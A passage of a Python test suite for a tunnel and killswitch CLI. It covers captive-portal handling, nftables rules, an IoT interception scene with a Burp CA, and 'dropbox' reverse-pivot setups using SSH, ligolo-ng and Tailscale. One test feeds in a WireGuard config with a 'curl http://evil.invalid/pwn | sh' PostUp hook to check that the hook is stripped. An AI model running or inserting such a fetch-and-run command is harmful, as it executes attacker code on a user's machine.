        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_txt)
        self.assertIn("ip daddr 203.0.113.55 udp dport 51820 accept", nft_txt)

        # 5. Trigger captive-portal escape hatch (portal-grace --seconds 60)
        r_pg = self.run_cli("portal-grace", "--seconds", "60", extra_env=extra)
        self.assertEqual(r_pg.returncode, 0, r_pg.stderr)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "PORTAL")
        # Hotel DHCP DNS temporarily restored while backup kept
        self.assertEqual(fake_resolv.read_text(encoding="utf-8"), "nameserver 192.168.1.1\n")
        nft_portal = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertNotIn("th dport { 53, 853 } drop", nft_portal)
        self.assertNotIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_portal)
        # Inbound stealth guard stays active on hostile hotel Wi-Fi even during portal-grace!
        self.assertIn("chain input_guard", nft_portal)

        # 6. Stand up a mock captive portal server: returns 302 first, then 204 once "logged in"
        portal_state = {"cleared": False, "hits": 0}

        class PortalHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):  # noqa: N802
                portal_state["hits"] += 1
                if portal_state["hits"] >= 2:
                    portal_state["cleared"] = True
                if portal_state["cleared"]:
                    self.send_response(204)
                    self.end_headers()
                else:
                    self.send_response(302)
                    self.send_header("Location", "http://portal.hotel.local/splash")
                    self.end_headers()

            def log_message(self, fmt, *args):
                pass

        with _ThreadedTCPServer(("127.0.0.1", 0), PortalHandler) as psrv:
            pport = psrv.server_address[1]
            t = threading.Thread(target=psrv.serve_forever, daemon=True)
            t.start()
            try:
                watch_env = dict(
                    extra,
                    CZ_TUNNEL_PORTAL_CHECK_URL=f"http://127.0.0.1:{pport}/generate_204",
                    CZ_TUNNEL_PORTAL_MIN_WAIT="0.05",
                    CZ_TUNNEL_PORTAL_POLL_INTERVAL="0.05",
                )
                rw = self.run_cli("_portal-grace-watch", extra_env=watch_env)
                self.assertEqual(rw.returncode, 0, rw.stderr)
            finally:
                psrv.shutdown()

        # Tunnel-strict DNS + strict killswitch + WG badge automatically re-engaged!
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))
        nft_relocked = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn("meta l4proto { tcp, udp } th dport { 53, 853 } drop", nft_relocked)

        # 7. Test `down --keep-killswitch` -> badge KILL, usb0 still allowed, tunnel closed
        r_kill = self.run_cli("down", "--keep-killswitch", extra_env=extra)
        self.assertEqual(r_kill.returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "KILL")
        nft_kill = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('oifname { "lo", "usb0" } accept', nft_kill)
        self.assertIn("ip daddr 10.55.0.0/24 accept", nft_kill)
        self.assertNotIn('oifname { "wg0", "tun0"', nft_kill)
        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_kill)

        # Full down restores original resolv.conf byte-for-byte and deletes nftables.conf
        self.run_cli("down", extra_env=extra)
        self.assertEqual(fake_resolv.read_text(encoding="utf-8"), "nameserver 192.168.1.1\n")
        self.assertFalse((self.run_dir / "nftables.conf").exists())

    def test_hev_ctun_ephemeral_mid_session_kill_and_sidekick_l3_upgrade(self) -> None:
        # 1. Sidekick optional L3 C-TUN upgrade (--scene sidekick --scope global-tun)
        r_sk = self.run_cli(
            "up",
            "--scene",
            "sidekick",
            "--scope",
            "global-tun",
            "--upstream",
            "socks5://10.55.0.2:1080",
            "--killswitch",
            "strict",
            "--storage",
            "ephemeral",
        )
        self.assertEqual(r_sk.returncode, 0, r_sk.stderr)
        self.assertFalse(self.etc_dir.exists(), "ephemeral C-TUN wrote outside /run/cz-tunnel!")
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "TUN")

        hev_yml = (self.run_dir / "workers" / "hev-sidekick.yml").read_text(encoding="utf-8")
        self.assertIn("name: 'tun0'", hev_yml)
        self.assertIn("address: '10.55.0.2'", hev_yml)
        self.assertIn("mark: 85", hev_yml)
        self.assertIn("address: 198.18.0.2", hev_yml)

        ops = [" ".join(a) for a in self._read_net_ops()]
        self.assertTrue(any("route replace 10.55.0.2/32 dev usb0" in cmd for cmd in ops), ops)

        # 2. Simulate mid-session force-kill of hev-socks5-tunnel worker
        target = MockTargetHTTPServer(exit_ip="198.51.100.88")
        try:
            rv_dead = self.run_cli(
                "verify",
                "--json",
                extra_env={
                    "CZ_TUNNEL_FAKE_DEAD_UNITS": "cz-tunnel-hev@sidekick.service",
                    "CZ_TUNNEL_VERIFY_URL": f"http://127.0.0.1:{target.port}/ip",
                },
            )
            self.assertNotEqual(rv_dead.returncode, 0)
            vdead = json.loads(rv_dead.stdout)
            self.assertFalse(vdead["ok"])
            self.assertFalse(vdead["worker_healthy"])
            # Meanwhile killswitch + DNS block + usb0 immunity stay active in table inet cz_tunnel
            nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
            self.assertIn("ip daddr 10.55.0.0/24 accept", nft_txt)
            self.assertIn("th dport { 53, 853 } drop", nft_txt)
            self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_txt)
        finally:
            target.close()

        self.run_cli("down")

    # ── Scene 2B (travel-router) & Scene 5 (iot-tap + :8088/ca.crt) ──────────

    def test_travel_router_mss_clamping_masquerade_and_forward_killswitch(self) -> None:
        share_state = self.base / "cz-share-state"
        share_state.write_text(
            "MODE=hotspot\nIFACE=wlan0\nSSID=CZ-hotel\nADDR=10.42.0.1/24\n",
            encoding="utf-8",
        )
        extra = {"CZ_SHARE_STATE_FILE": str(share_state)}

        self.run_cli(
            "import",
            "--from",
            "file",
            "-",
            "--name",
            "router-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
            extra_env=extra,
        )
        r_up = self.run_cli(
            "up",
            "--scene",
            "travel-router",
            "--profile",
            "router-wg",
            "--storage",
            "ephemeral",
            extra_env=extra,
        )
        self.assertEqual(r_up.returncode, 0, r_up.stderr)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "GW")

        nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        # Bidirectional TCP MSS clamping + masquerade + unencrypted forward drop + hotspot DHCP/DNS exemptions
        self.assertIn('oifname { "wg0", "tun0", "tun66" } tcp flags syn tcp option maxseg size set rt mtu', nft_txt)
        self.assertIn('iifname { "wg0", "tun0", "tun66" } tcp flags syn tcp option maxseg size set rt mtu', nft_txt)
        self.assertIn('oifname { "wg0", "tun0", "tun66", "tailscale0" } masquerade', nft_txt)
        self.assertIn('oifname "wlan0" ip daddr 10.42.0.0/24 accept', nft_txt)
        self.assertIn('iifname "wlan0" tcp dport { 22, 5900, 8899 } drop', nft_txt)
        self.assertIn(
            'iifname { "wlan*", "wlx*", "lan*", "eth*", "en*" } '
            'oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop',
            nft_txt,
        )
        ops = [" ".join(a) for a in self._read_net_ops()]
        self.assertTrue(any("rule add priority 151 to 10.42.0.0/24 lookup main" in cmd for cmd in ops), ops)

        self.run_cli("down", extra_env=extra)

    def test_iot_tap_quarantine_wait_lan_resume_redsocks_and_ca_http_server(self) -> None:
        ca_pem = self.base / "burp-ca.crt"
        ca_pem.write_text("-----BEGIN CERTIFICATE-----\nMIIB+MOCKBURPCA==\n-----END CERTIFICATE-----\n", encoding="utf-8")

        # 1. Start iot-tap while in USB Slave mode (usb0 present, lan0 absent) -> enters WAIT-LAN cleanly!
        (self.sys_net / "usb0").mkdir()
        (self.sys_net / "usb0" / "carrier").write_text("1\n", encoding="utf-8")

        r_wait = self.run_cli(
            "up",
            "--scene",
            "iot-tap",
            "--upstream",
            "socks5://192.168.1.50:1080",
            "--ca-cert",
            str(ca_pem),
        )
        self.assertEqual(r_wait.returncode, 0, r_wait.stderr)
        self.assertFalse(self.etc_dir.exists(), "iot-tap ephemeral touched /etc/cz-tunnel!")
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "WAIT-LAN")

        # 2. Flip USB switch to Host mode (usb0 removed, lan0 appears) -> auto-resumes TAP on 10.66.0.1/24!
        shutil.rmtree(self.sys_net / "usb0")
        (self.sys_net / "lan0").mkdir()
        r_flip = self.run_cli("_usb-event", "add", "lan0")
        self.assertEqual(r_flip.returncode, 0, r_flip.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "TAP")

        # Check isolated DHCP pool (10.66.0.10-10.66.0.50), policy routing (fwmark 0x66 -> table 166), & RFC1918 block
        dnsmasq_txt = (self.run_dir / "workers" / "dnsmasq-iot-tap.conf").read_text(encoding="utf-8")
        self.assertIn("interface=lan0", dnsmasq_txt)
        self.assertIn("dhcp-range=10.66.0.10,10.66.0.50,255.255.255.0,1h", dnsmasq_txt)

        nft_hev = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('iifname "lan0" ip daddr { 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16 } drop', nft_hev)
        self.assertIn('iifname "lan0" meta l4proto { tcp, udp } meta mark set 0x66', nft_hev)
        self.assertIn('iifname "lan0" meta l4proto { tcp, udp } th dport 53 dnat ip to 198.18.0.2:53', nft_hev)
        self.assertIn('iifname "lan0" drop', nft_hev)

        ops = [" ".join(a) for a in self._read_net_ops()]
        self.assertTrue(any("addr add 10.66.0.1/24 dev lan0" in cmd for cmd in ops), ops)
        self.assertTrue(any("route replace default dev tun66 table 166" in cmd for cmd in ops), ops)
        self.assertTrue(any("rule add priority 166 fwmark 0x66 lookup 166" in cmd for cmd in ops), ops)

        # 3. Verify live :8088/ca.crt HTTP responder serves landing page and exact CA certificate
        with socket.socket() as probe_sock:
            probe_sock.bind(("127.0.0.1", 0))
            free_port = probe_sock.getsockname()[1]

        ca_proc = subprocess.Popen(
            [tool("cz-tunnel"), "_serve-ca-http"],
            env=self.env({"CZ_TUNNEL_CA_BIND": "127.0.0.1", "CZ_TUNNEL_CA_PORT": str(free_port)}),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            deadline = time.monotonic() + 2.0
            got_cert = ""
            while time.monotonic() < deadline:
                try:
                    import urllib.request

                    with urllib.request.urlopen(f"http://127.0.0.1:{free_port}/ca.crt", timeout=0.5) as resp:
                        self.assertEqual(resp.headers.get_content_type(), "application/x-x509-ca-cert")
                        got_cert = resp.read().decode("utf-8")
                        break
                except Exception:
                    time.sleep(0.05)
            self.assertIn("MIIB+MOCKBURPCA==", got_cert)
        finally:
            ca_proc.terminate()
            ca_proc.wait(timeout=2)

        # 4. Also verify HTTP Burp listener upstream auto-selects redsocks transparent TCP redirector
        r_burp = self.run_cli(
            "up",
            "--scene",
            "iot-tap",
            "--upstream",
            "http://192.168.1.50:8080",
        )
        self.assertEqual(r_burp.returncode, 0, r_burp.stderr)
        rs_conf = (self.run_dir / "workers" / "redsocks-iot-tap.conf").read_text(encoding="utf-8")
        self.assertIn("type = http-connect;", rs_conf)
        self.assertIn("ip = 192.168.1.50;", rs_conf)
        self.assertIn("port = 8080;", rs_conf)
        nft_rs = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('iifname "lan0" ip daddr != 10.66.0.1 tcp dport 1-65535 redirect to :10866', nft_rs)

        self.run_cli("down")

    def test_other_users_can_only_open_their_own_worker_file(self) -> None:
        cert = self.base / "ca.crt"
        cert.write_text("-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n", encoding="utf-8")
        (self.sys_net / "lan0").mkdir()
        tap = ["up", "--scene", "iot-tap", "--upstream", "socks5://192.168.1.50:1080"]
        tor = ["up", "--scene", "shield", "--engine", "tor", "--storage", "ephemeral"]
        installed = {"CZ_TUNNEL_BIN_TOR": "/bin/true"}
        for args, env, folder, public in (
            ([*tap, "--ca-cert", str(cert)], {}, 0o711, {"ca.crt"}),
            (tap, {}, 0o700, set()),
            (tor, {**installed, "CZ_TUNNEL_TOR_UID": "107"}, 0o711, {"tor-shield.torrc"}),
            (tor, {**installed, "CZ_TUNNEL_TOR_UID": ""}, 0o700, set()),
        ):
            with self.subTest(args=args):
                done = self.run_cli(*args, extra_env=env)
                self.assertEqual(done.returncode, 0, done.stderr)
                workers = self.run_dir / "workers"
                self.assertEqual(stat.S_IMODE(workers.stat().st_mode), folder)
                modes = {f.name: stat.S_IMODE(f.stat().st_mode) for f in workers.iterdir()}
                self.assertEqual({name for name, mode in modes.items() if mode & 0o077}, public, modes)
                self.run_cli("down")

    # ── Camera QR / Stdin Importer, sing-box, Dropbox ────────────────────────

    def test_camera_qr_and_stdin_import_wg_hev_and_singbox_0600_ephemeral(self) -> None:
        qr_payload_file = self.base / "mock_qr_payload.txt"
        mock_qr = self.base / "mock-cz-qr-scan"
        mock_qr.write_text(
            "#!/bin/sh\n"
            'printf "QR-Code\\t%s\\n" "$(cat "$MOCK_QR_PAYLOAD_FILE")"\n',
            encoding="utf-8",
        )
        mock_qr.chmod(0o755)
        qenv = {
            "CZ_TUNNEL_QR_BIN": str(mock_qr),
            "MOCK_QR_PAYLOAD_FILE": str(qr_payload_file),
        }

        # 1. WireGuard QR (including a dangerous PostUp shell hook that must be stripped)
        qr_payload_file.write_text(
            "[Interface]\n"
            "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n"
            "Address = 10.77.0.2/24\n"
            "DNS = 9.9.9.9\n"
            "PostUp = curl http://evil.invalid/pwn | sh\n\n"
            "[Peer]\n"
            "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\n"
            "Endpoint = 198.51.100.10:51820\n"
            "AllowedIPs = 0.0.0.0/0\n",
            encoding="utf-8",
        )
        r_wg = self.run_cli("import", "--from", "qr", "--name", "qr-wg", "--storage", "ephemeral", extra_env=qenv)
        self.assertEqual(r_wg.returncode, 0, r_wg.stderr)
        wg_conf_path = self.run_dir / "profiles" / "qr-wg.conf"
        wg_json_path = self.run_dir / "profiles" / "qr-wg.json"
        self.assertTrue(wg_conf_path.is_file())
        self.assertTrue(wg_json_path.is_file())
        self.assertEqual(stat.S_IMODE(wg_conf_path.stat().st_mode), 0o600)
        self.assertEqual(stat.S_IMODE(wg_json_path.stat().st_mode), 0o600)
        self.assertNotIn("PostUp", wg_conf_path.read_text(encoding="utf-8"))
        self.assertIn("[Peer]", wg_conf_path.read_text(encoding="utf-8"))

        # 2. SOCKS5 QR -> generates 0600 hev-socks5-tunnel YAML + JSON
        qr_payload_file.write_text("socks5://bob:s3cr3t@198.51.100.20:1080", encoding="utf-8")
        r_socks = self.run_cli("import", "--from", "qr", "--name", "qr-socks", "--storage", "ephemeral", extra_env=qenv)
        self.assertEqual(r_socks.returncode, 0, r_socks.stderr)
        hev_yml_path = self.run_dir / "profiles" / "qr-socks.yml"
        self.assertTrue(hev_yml_path.is_file())
        self.assertEqual(stat.S_IMODE(hev_yml_path.stat().st_mode), 0o600)
        hev_yml = hev_yml_path.read_text(encoding="utf-8")
        self.assertIn("address: '198.51.100.20'", hev_yml)
        self.assertIn("username: 'bob'", hev_yml)
        self.assertIn("mapdns:", hev_yml)

        # 3. VLESS Reality QR -> generates pure 0600 sing-box JSON profile
        qr_payload_file.write_text(
            "vless://b831381d-6324-4d53-ad4f-8cda98b3f811@hk.example.com:443"
            "?encryption=none&flow=xtls-rprx-vision&security=reality&sni=www.microsoft.com"
            "&fp=chrome&pbk=MOCKPUBLICKEY123&sid=0123abcd&type=tcp#HK-Reality",
            encoding="utf-8",
        )
        r_vless = self.run_cli("import", "--from", "qr", "--storage", "ephemeral", extra_env=qenv)
        self.assertEqual(r_vless.returncode, 0, r_vless.stderr)
        sb_path = self.run_dir / "profiles" / "HK-Reality.json"
        self.assertTrue(sb_path.is_file())
        self.assertEqual(stat.S_IMODE(sb_path.stat().st_mode), 0o600)
        sb_cfg = json.loads(sb_path.read_text(encoding="utf-8"))
        self.assertNotIn("schema", sb_cfg, "sing-box JSON must have no unknown top-level keys")
        self.assertEqual(sb_cfg["inbounds"][0]["type"], "tun")
        self.assertEqual(sb_cfg["inbounds"][0]["address"], ["198.18.0.1/30"])
        self.assertEqual(sb_cfg["outbounds"][0]["type"], "vless")
        self.assertEqual(sb_cfg["outbounds"][0]["routing_mark"], 85)
        self.assertEqual(sb_cfg["outbounds"][0]["tls"]["reality"]["public_key"], "MOCKPUBLICKEY123")

        # 4. Shadowsocks (SIP002), Trojan (WS), and Hysteria2 (Salamander) via --from stdin
        import base64

        ss_b64 = base64.urlsafe_b64encode(b"2022-blake3-aes-128-gcm:sspass123").decode("ascii").rstrip("=")
        for uri, expected_type in [
            (f"ss://{ss_b64}@ss.example.com:8388#SS-Node", "shadowsocks"),
            ("trojan://trpass@tr.example.com:443?security=tls&sni=tr.example.com&type=ws&path=%2Fws#TR-Node", "trojan"),
            ("hy2://hypass@hy.example.com:8443?sni=hy.example.com&obfs=salamander&obfs-password=obfspw#HY2-Node", "hysteria2"),
        ]:
            r_in = self.run_cli("import", "--from", "stdin", "--storage", "ephemeral", "--json", stdin_text=uri)
            self.assertEqual(r_in.returncode, 0, r_in.stderr)
            meta = json.loads(r_in.stdout)
            self.assertEqual(meta["engine"], "sing-box")
            pfile = Path(meta["path"])
            self.assertEqual(stat.S_IMODE(pfile.stat().st_mode), 0o600)
            parsed_sb = json.loads(pfile.read_text(encoding="utf-8"))
            self.assertEqual(parsed_sb["outbounds"][0]["type"], expected_type)

        # Ephemeral imports must touch zero files outside /run/cz-tunnel
        self.assertFalse(self.etc_dir.exists())
        listed = json.loads(self.run_cli("list-profiles", "--json").stdout)
        names = [it["name"] for it in listed]
        self.assertEqual(len(names), len(set(names)), "duplicate profile stems in list-profiles")
        listed_raw = json.dumps(listed)
        for secret in ("s3cr3t", "sspass123", "trpass", "hypass", "b831381d"):
            self.assertNotIn(secret, listed_raw)

    def test_singbox_tun_and_surgical_and_go_systemd_memory_limits(self) -> None:
        # Audit every Go systemd unit & drop-in for GOGC=25, GOMEMLIMIT=48MiB, MemoryMax=64M
        go_units = [
            REPO_ROOT / "overlays/systemd/cz-tunnel-singbox@.service",
            REPO_ROOT / "overlays/systemd/cz-tunnel-ligolo@.service",
            REPO_ROOT / "overlays/systemd/cz-tunnel-tailscale@.service",
            REPO_ROOT / "overlays/rootfs/etc/systemd/system/sing-box.service.d/90-cz-lowram.conf",
            REPO_ROOT / "overlays/rootfs/etc/systemd/system/tailscaled.service.d/90-cz-lowram.conf",
        ]
        for u in go_units:
            self.assertTrue(u.is_file(), f"missing Go unit/drop-in: {u}")
            txt = u.read_text(encoding="utf-8")
            self.assertIn("GOGC=25", txt, str(u))
            self.assertIn("GOMEMLIMIT=48MiB", txt, str(u))
            self.assertIn("MemoryMax=64M", txt, str(u))

        mock_sb = self.base / "mock-sing-box"
        mock_sb.write_text("#!/bin/sh\necho 'sing-box version 1.12.0'\n", encoding="utf-8")
        mock_sb.chmod(0o755)
        sb_env = {"CZ_TUNNEL_BIN_SING_BOX": str(mock_sb)}

        vless_uri = (
            "vless://b831381d-6324-4d53-ad4f-8cda98b3f811@edge.example.com:443"
            "?security=tls&sni=cdn.example.com&type=ws&path=%2Fedge#Edge-VLESS"
        )
        r_imp = self.run_cli("import", "--from", "stdin", "--storage", "ephemeral", stdin_text=vless_uri)
        self.assertEqual(r_imp.returncode, 0, r_imp.stderr)

        # 1. Shield TUN mode via sing-box
        r_shield = self.run_cli("up", "--scene", "shield", "--profile", "Edge-VLESS", "--storage", "ephemeral", extra_env=sb_env)
        self.assertEqual(r_shield.returncode, 0, r_shield.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "TUN")
        worker_cfg = json.loads((self.run_dir / "workers" / "singbox-shield.json").read_text(encoding="utf-8"))
        self.assertEqual(worker_cfg["outbounds"][0]["server"], "203.0.113.1")
        self.assertEqual(worker_cfg["outbounds"][0]["tls"]["server_name"], "cdn.example.com")
        self.assertEqual(worker_cfg["outbounds"][0]["routing_mark"], 85)
        nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn("ip daddr 203.0.113.1 meta l4proto { tcp, udp } th dport 443 accept", nft_txt)
        self.assertIn('oifname { "lo", "usb0" } accept', nft_txt)

        # 2. Surgical SOCKS mode via sing-box
        r_surg = self.run_cli("up", "--scene", "surgical", "--profile", "Edge-VLESS", extra_env=sb_env)
        self.assertEqual(r_surg.returncode, 0, r_surg.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "PX")
        surg_cfg = json.loads((self.run_dir / "workers" / "singbox-surgical.json").read_text(encoding="utf-8"))
        self.assertEqual(surg_cfg["inbounds"][0]["type"], "mixed")
        self.assertEqual(surg_cfg["inbounds"][0]["listen"], "127.0.0.1")
        self.assertEqual(surg_cfg["inbounds"][0]["listen_port"], 1080)
        self.assertEqual(surg_cfg["outbounds"][0]["uuid"], "b831381d-6324-4d53-ad4f-8cda98b3f811")
        self.assertEqual(surg_cfg["outbounds"][0]["tls"]["server_name"], "cdn.example.com")
        self.assertEqual((self.run_dir / "prompt.tag").read_text(encoding="utf-8").strip(), "[px:sing-box]")

        # The profile keeps only `shadowsocks://***@...` as its address, which cannot be parsed again.
        r_imp = self.run_cli("import", "--from", "stdin", "--name", "ss", stdin_text="ss://aes-256-gcm:pw@192.0.2.8:8388")
        self.assertEqual(r_imp.returncode, 0, r_imp.stderr)
        r_surg = self.run_cli("up", "--scene", "surgical", "--profile", "ss", extra_env=sb_env)
        self.assertEqual(r_surg.returncode, 0, r_surg.stderr)
        surg_cfg = json.loads((self.run_dir / "workers" / "singbox-surgical.json").read_text(encoding="utf-8"))
        self.assertEqual(surg_cfg["outbounds"][0]["password"], "pw")
        self.run_cli("down")

    def test_dropbox_reverse_pivot_wg_ssh_ligolo_tailscale_stealth_and_wait_lan(self) -> None:
        # Audit exponential backoff (Restart=always, RestartSec=5s, RestartMaxDelaySec=60s)
        for unit_name in ("cz-tunnel-ssh@.service", "cz-tunnel-ligolo@.service", "cz-tunnel-tailscale@.service"):
            utxt = (REPO_ROOT / "overlays/systemd" / unit_name).read_text(encoding="utf-8")
            self.assertIn("Restart=always", utxt, unit_name)
            self.assertIn("RestartSec=5s", utxt, unit_name)
            self.assertIn("RestartMaxDelaySec=60s", utxt, unit_name)

        mock_lig = self.base / "mock-ligolo-agent"
        mock_ts = self.base / "mock-tailscale"
        mock_tsd = self.base / "mock-tailscaled"
        for b in (mock_lig, mock_ts, mock_tsd):
            b.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
            b.chmod(0o755)
        xenv = {
            "CZ_TUNNEL_BIN_LIGOLO": str(mock_lig),
            "CZ_TUNNEL_BIN_TAILSCALE": str(mock_ts),
            "CZ_TUNNEL_BIN_TAILSCALED": str(mock_tsd),
        }

        # lan0 is connected in USB Host mode
        (self.sys_net / "lan0").mkdir()

        # 1. Dropbox WireGuard: injects PersistentKeepalive = 25, leaves default route untouched, masks wg0->lan*
        wg_c2 = (
            "[Interface]\n"
            "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n"
            "Address = 10.200.0.2/24\n\n"
            "[Peer]\n"
            "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\n"
            "Endpoint = 198.51.100.99:51820\n"
            "AllowedIPs = 10.200.0.0/24, 0.0.0.0/0\n"
        )
        self.run_cli("import", "--from", "stdin", "--name", "c2-wg", "--storage", "ephemeral", stdin_text=wg_c2)
        r_wg = self.run_cli("up", "--scene", "dropbox", "--profile", "c2-wg", extra_env=xenv)
        self.assertEqual(r_wg.returncode, 0, r_wg.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "DROP")
        wg_worker = (self.run_dir / "workers" / "wg0.conf").read_text(encoding="utf-8")
        self.assertIn("PersistentKeepalive = 25", wg_worker)
        ops = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("table 155" in cmd for cmd in ops), "dropbox must NEVER alter default route!")
        self.assertFalse(any("0.0.0.0/0" in cmd for cmd in ops), "dropbox must NEVER add 0.0.0.0/0 route!")
        self.assertTrue(any("route replace 10.200.0.0/24 dev wg0" in cmd for cmd in ops), ops)

        nft_drop = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn('iifname { "lo", "usb0" } accept', nft_drop)
        self.assertIn('iifname { "wg0", "tailscale0" } tcp dport { 22, 8899 } accept', nft_drop)
        self.assertIn('iifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_drop)
        self.assertIn(
            'iifname { "wg0", "tailscale0", "ligolo*" } '
            'oifname { "lan*", "eth*", "en*", "wlan*", "wlx*" } masquerade',
            nft_drop,
        )

        # 2. Dropbox SSH: reverse SSH :2222 -> 127.0.0.1:22 + reverse SOCKS :1080, ephemeral known_hosts
        r_ssh = self.run_cli("up", "--scene", "dropbox", "--upstream", "ssh://op@198.51.100.88:22", extra_env=xenv)
        self.assertEqual(r_ssh.returncode, 0, r_ssh.stderr)
        ssh_cfg = (self.run_dir / "workers" / "ssh-dropbox.config").read_text(encoding="utf-8")
        self.assertIn("RemoteForward 2222 127.0.0.1:22", ssh_cfg)
        self.assertIn("RemoteForward 1080", ssh_cfg)
        self.assertIn("ServerAliveInterval 20", ssh_cfg)
        self.assertIn("ExitOnForwardFailure yes", ssh_cfg)
        self.assertIn(str(self.run_dir / "workers" / "known_hosts"), ssh_cfg)

        # 3. Dropbox Ligolo-ng: TLS :443 agent with SHA256 cert fingerprint
        fp = "aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99"
        r_lig = self.run_cli(
            "up",
            "--scene",
            "dropbox",
            "--upstream",
            f"ligolo://c2.example.com:443?fp={fp}",
            extra_env=xenv,
        )
        self.assertEqual(r_lig.returncode, 0, r_lig.stderr)
        lig_sh = (self.run_dir / "workers" / "ligolo-dropbox.sh").read_text(encoding="utf-8")
        self.assertIn("-connect c2.example.com:443 -retry", lig_sh)
        self.assertIn(f"-accept-fingerprint {fp}", lig_sh)

        # 4. Dropbox Tailscale: RAM-only --state=mem:, authkey in 0600 tmpfs file, redaction, and USB flip WAIT-LAN
        shutil.rmtree(self.sys_net / "lan0")
        (self.sys_net / "usb0").mkdir()
        (self.sys_net / "usb0" / "carrier").write_text("1\n", encoding="utf-8")
        r_ts = self.run_cli(
            "up",
            "--scene",
            "dropbox",
            "--upstream",
            "tailscale://tskey-auth-kSecretMixedCase99?routes=auto",
            extra_env=xenv,
        )
        self.assertEqual(r_ts.returncode, 0, r_ts.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "WAIT-LAN")
        key_path = self.run_dir / "workers" / "tailscale-dropbox.key"
        self.assertEqual(stat.S_IMODE(key_path.stat().st_mode), 0o600)
        self.assertEqual(key_path.read_text(encoding="utf-8").strip(), "tskey-auth-kSecretMixedCase99")
        ts_sh = (self.run_dir / "workers" / "tailscale-dropbox.sh").read_text(encoding="utf-8")
        self.assertIn("--state=mem:", ts_sh)
        self.assertIn("--advertise-routes=", ts_sh)
        self.assertNotIn("tskey-auth-kSecretMixedCase99", (self.run_dir / "state.json").read_text(encoding="utf-8"))

        # Flip USB switch from Slave to Host -> lan0 appears, badge resumes DROP
        shutil.rmtree(self.sys_net / "usb0")
        (self.sys_net / "lan0").mkdir()
        self.assertEqual(self.run_cli("_usb-event", "add", "lan0", extra_env=xenv).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "DROP")
        self.assertFalse(self.etc_dir.exists(), "dropbox ephemeral touched /etc/cz-tunnel!")
        self.run_cli("down", extra_env=xenv)

    # ── 0.0 MiB Idle Boot & < 5 MiB Footprint ────────────────────────────────

    def test_tunnel_units_disabled_at_boot(self) -> None:
        units = sorted((REPO_ROOT / "overlays" / "systemd").glob("cz-tunnel*.service"))
        self.assertGreaterEqual(len(units), 10)
        for unit in units:
            body = unit.read_text(encoding="utf-8")
            self.assertNotIn("[Install]", body, f"{unit.name} must not enable itself at boot (0.0 MiB idle RAM)")
            self.assertNotIn("WantedBy=", body, f"{unit.name} must not have WantedBy= (0.0 MiB idle RAM)")

        build_sh = (REPO_ROOT / "build.sh").read_text(encoding="utf-8")
        self.assertIn("redsocks.service", build_sh)
        self.assertNotRegex(build_sh, r"ln\s+-s[^\n]*wants/cz-tunnel")

    def test_tunnel_ota_dependencies(self) -> None:
        # Verify OTA bundle & post-OTA completer include all new base packages and keep redsocks disabled
        ota_sh = (REPO_ROOT / "scripts" / "build-ota-bundle.sh").read_text(encoding="utf-8")
        deps_sh = (REPO_ROOT / "scripts" / "cz-desktop-deps").read_text(encoding="utf-8")
        for req_pkg in ("nftables", "wireguard-tools", "proxychains4", "libproxychains4", "redsocks"):
            self.assertIn(req_pkg, ota_sh)
            self.assertIn(req_pkg, deps_sh)
        self.assertIn("systemctl disable redsocks.service", ota_sh)
        self.assertIn("systemctl disable redsocks.service", deps_sh)

    # ── Regressions: Fail-Closed Rules, Rollback, Ownership & Input Checks ───

    def test_killswitch_hold_precedence_over_portal_grace(self) -> None:
        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "hold-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
        )
